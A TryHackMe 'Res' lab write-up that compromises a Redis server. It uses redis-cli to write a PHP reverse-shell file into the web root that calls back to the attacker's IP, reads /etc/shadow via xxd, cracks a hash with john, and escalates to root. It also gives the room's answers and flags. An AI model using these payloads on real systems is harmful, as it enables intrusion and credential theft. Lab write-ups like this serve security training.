# TryHackMe — Res Room Simple Writeup By Karthikeyan Nagaraj

- **Source URL:** https://infosecwriteups.com/tryhackme-res-room-simple-writeup-by-karthikeyan-nagaraj-8320a012b7c7?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20230519170753/https://infosecwriteups.com/tryhackme-res-room-simple-writeup-by-karthikeyan-nagaraj-8320a012b7c7
- **Fetched:** 2026-12-12
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/2639 (id 2639)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# TryHackMe — Res Room Simple Enumeration Writeup By Karthikeyan Nagaraj | Redis

## Hack into a vulnerable database server with an in-memory data structure in this semi-guided challenge | 2023

--

## Introduction:

- This is a Paid Room in TryHackMe that consists the Concept of Redis Database server.
- Substitute the values in places of syntax or Machine IP etc.

Make sure to Connect with TryHackMe’s VPN or start the Attackbox


## Basic Recon — Nmap:

```
sudo nmap -p- -sV -A <Machine-IP>
PORT     STATE SERVICE VERSION
80/tcp   open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Apache2 Ubuntu Default Page: It works
|_http-server-header: Apache/2.4.18 (Ubuntu)
6379/tcp open  redis   Redis key-value store 6.0.7
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.93%E=4%D=5/10%OT=80%CT=1%CU=32466%PV=Y%DS=2%DC=T%G=Y%TM=645B746
OS:7%P=x86_64-pc-linux-gnu)SEQ(SP=103%GCD=1%ISR=10D%TI=Z%CI=I%II=I%TS=8)OPS
OS:(O1=M508ST11NW7%O2=M508ST11NW7%O3=M508NNT11NW7%O4=M508ST11NW7%O5=M508ST1
OS:1NW7%O6=M508ST11)WIN(W1=68DF%W2=68DF%W3=68DF%W4=68DF%W5=68DF%W6=68DF)ECN
OS:(R=Y%DF=Y%T=40%W=6903%O=M508NNSNW7%CC=Y%Q=)T1(R=Y%DF=Y%T=40%S=O%A=S+%F=A
OS:S%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T5(R
OS:=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F
OS:=R%O=%RD=0%Q=)T7(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)U1(R=Y%DF=N%
OS:T=40%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=Y%DFI=N%T=40%CD
OS:=S)
Network Distance: 2 hops
TRACEROUTE (using port 5900/tcp)
HOP RTT       ADDRESS
1   167.59 ms 10.11.0.1 (10.11.0.1)
2   167.66 ms 10.10.195.2 (10.10.195.2)
```
# Task 1 — Resy Set Go

## 1. Scan the machine, how many ports are open?

`Ans: 2`
## 2. What’s is the database management system installed on the server?

`Ans: redis`
## 3. What port is the database management system running on?

`Ans: 6379`
## 4. What’s is the version of management system installed on the server?

`Ans: 6.0.7`
## 5. Compromise the machine and locate user.txt

Let’s Connect with `redis-cli` using the below syntax

`redis-cli -h <Machine-IP>`
We found a Username — `vianka,` so let’s Enumerate Further

1. Let’s try to Upload a Reverse Shell using the Following Commands inside the **redis-cli**

```
config set dir /var/www/html
config set dbfilename shell.php
set test "<?php exec(\"/bin/bash -c 'bash -i > /dev/tcp/10.11.36.171/4444 0>&1'\"); ?>"
save
```
2\. Now, let’s start a netcat listener using the Following Command

`nc -lvp 4444`
3\. Then Navigate to **http://\<Machine-IP>/shell.php**

`Ans: thm{red1s_rce_w1thout_credent1als}` ## 6. What is the local user account password?

On Analysing [GTFObins](https://gtfobins.github.io/gtfobins/xxd/#suid) we found a binary to read files with sudo permissions,

1. So let’s first make our shell interactive with the python command
2. Then we try to read /etc/shadow file using the Following Commands

```
$ python3 -c "import pty; pty.spawn('/bin/bash')"
$ LFILE=/etc/shadow 
$ /usr/bin/xxd "$LFILE" | /usr/bin/xxd -r
root:!:18507:0:99999:7:::
daemon:*:17953:0:99999:7:::
bin:*:17953:0:99999:7:::
sys:*:17953:0:99999:7:::
sync:*:17953:0:99999:7:::
games:*:17953:0:99999:7:::
man:*:17953:0:99999:7:::
lp:*:17953:0:99999:7:::
mail:*:17953:0:99999:7:::
news:*:17953:0:99999:7:::
uucp:*:17953:0:99999:7:::
proxy:*:17953:0:99999:7:::
www-data:*:17953:0:99999:7:::
backup:*:17953:0:99999:7:::
list:*:17953:0:99999:7:::
irc:*:17953:0:99999:7:::
gnats:*:17953:0:99999:7:::
nobody:*:17953:0:99999:7:::
systemd-timesync:*:17953:0:99999:7:::
systemd-network:*:17953:0:99999:7:::
systemd-resolve:*:17953:0:99999:7:::
systemd-bus-proxy:*:17953:0:99999:7:::
syslog:*:17953:0:99999:7:::
_apt:*:17953:0:99999:7:::
messagebus:*:18506:0:99999:7:::
uuidd:*:18506:0:99999:7:::
vianka:$6$2p.tSTds$qWQfsXwXOAxGJUBuq2RFXqlKiql3jxlwEWZP6CWXm7kIbzR6WzlxHR.UHmi.hc1/TuUOUBo/jWQaQtGSXwvri0:18507:0:99999:7:::
```
3\. Now copy and store the hash of **viankahash.txt** in your system. **(Make sure to check the hash if you paste the hash via the terminal)**

4\. Now Let’s use john to crack the password using the below command

```
$ john hash.txt
Using default input encoding: UTF-8
Loaded 1 password hash (sha512crypt, crypt(3) $6$ [SHA512 256/256 AVX2 4x])
Almost done: Processing the remaining buffered candidate passwords, if any.
Proceeding with wordlist:/usr/share/john/password.lst
beautiful1       (vianka)     
Session completed.
```
`Ans: beautiful1`
## 7. Escalate privileges and obtain root.txt

1. Now Let’s Login as **vianka**
**beautiful1**
 using the command **su vianka**
 and let’s check what commands vianka can run

2\. She can run all commands so lets sudo it

```
sudo su
cat /root/root.txt
```
`Ans: thm{xxd_pr1v_escalat1on}`
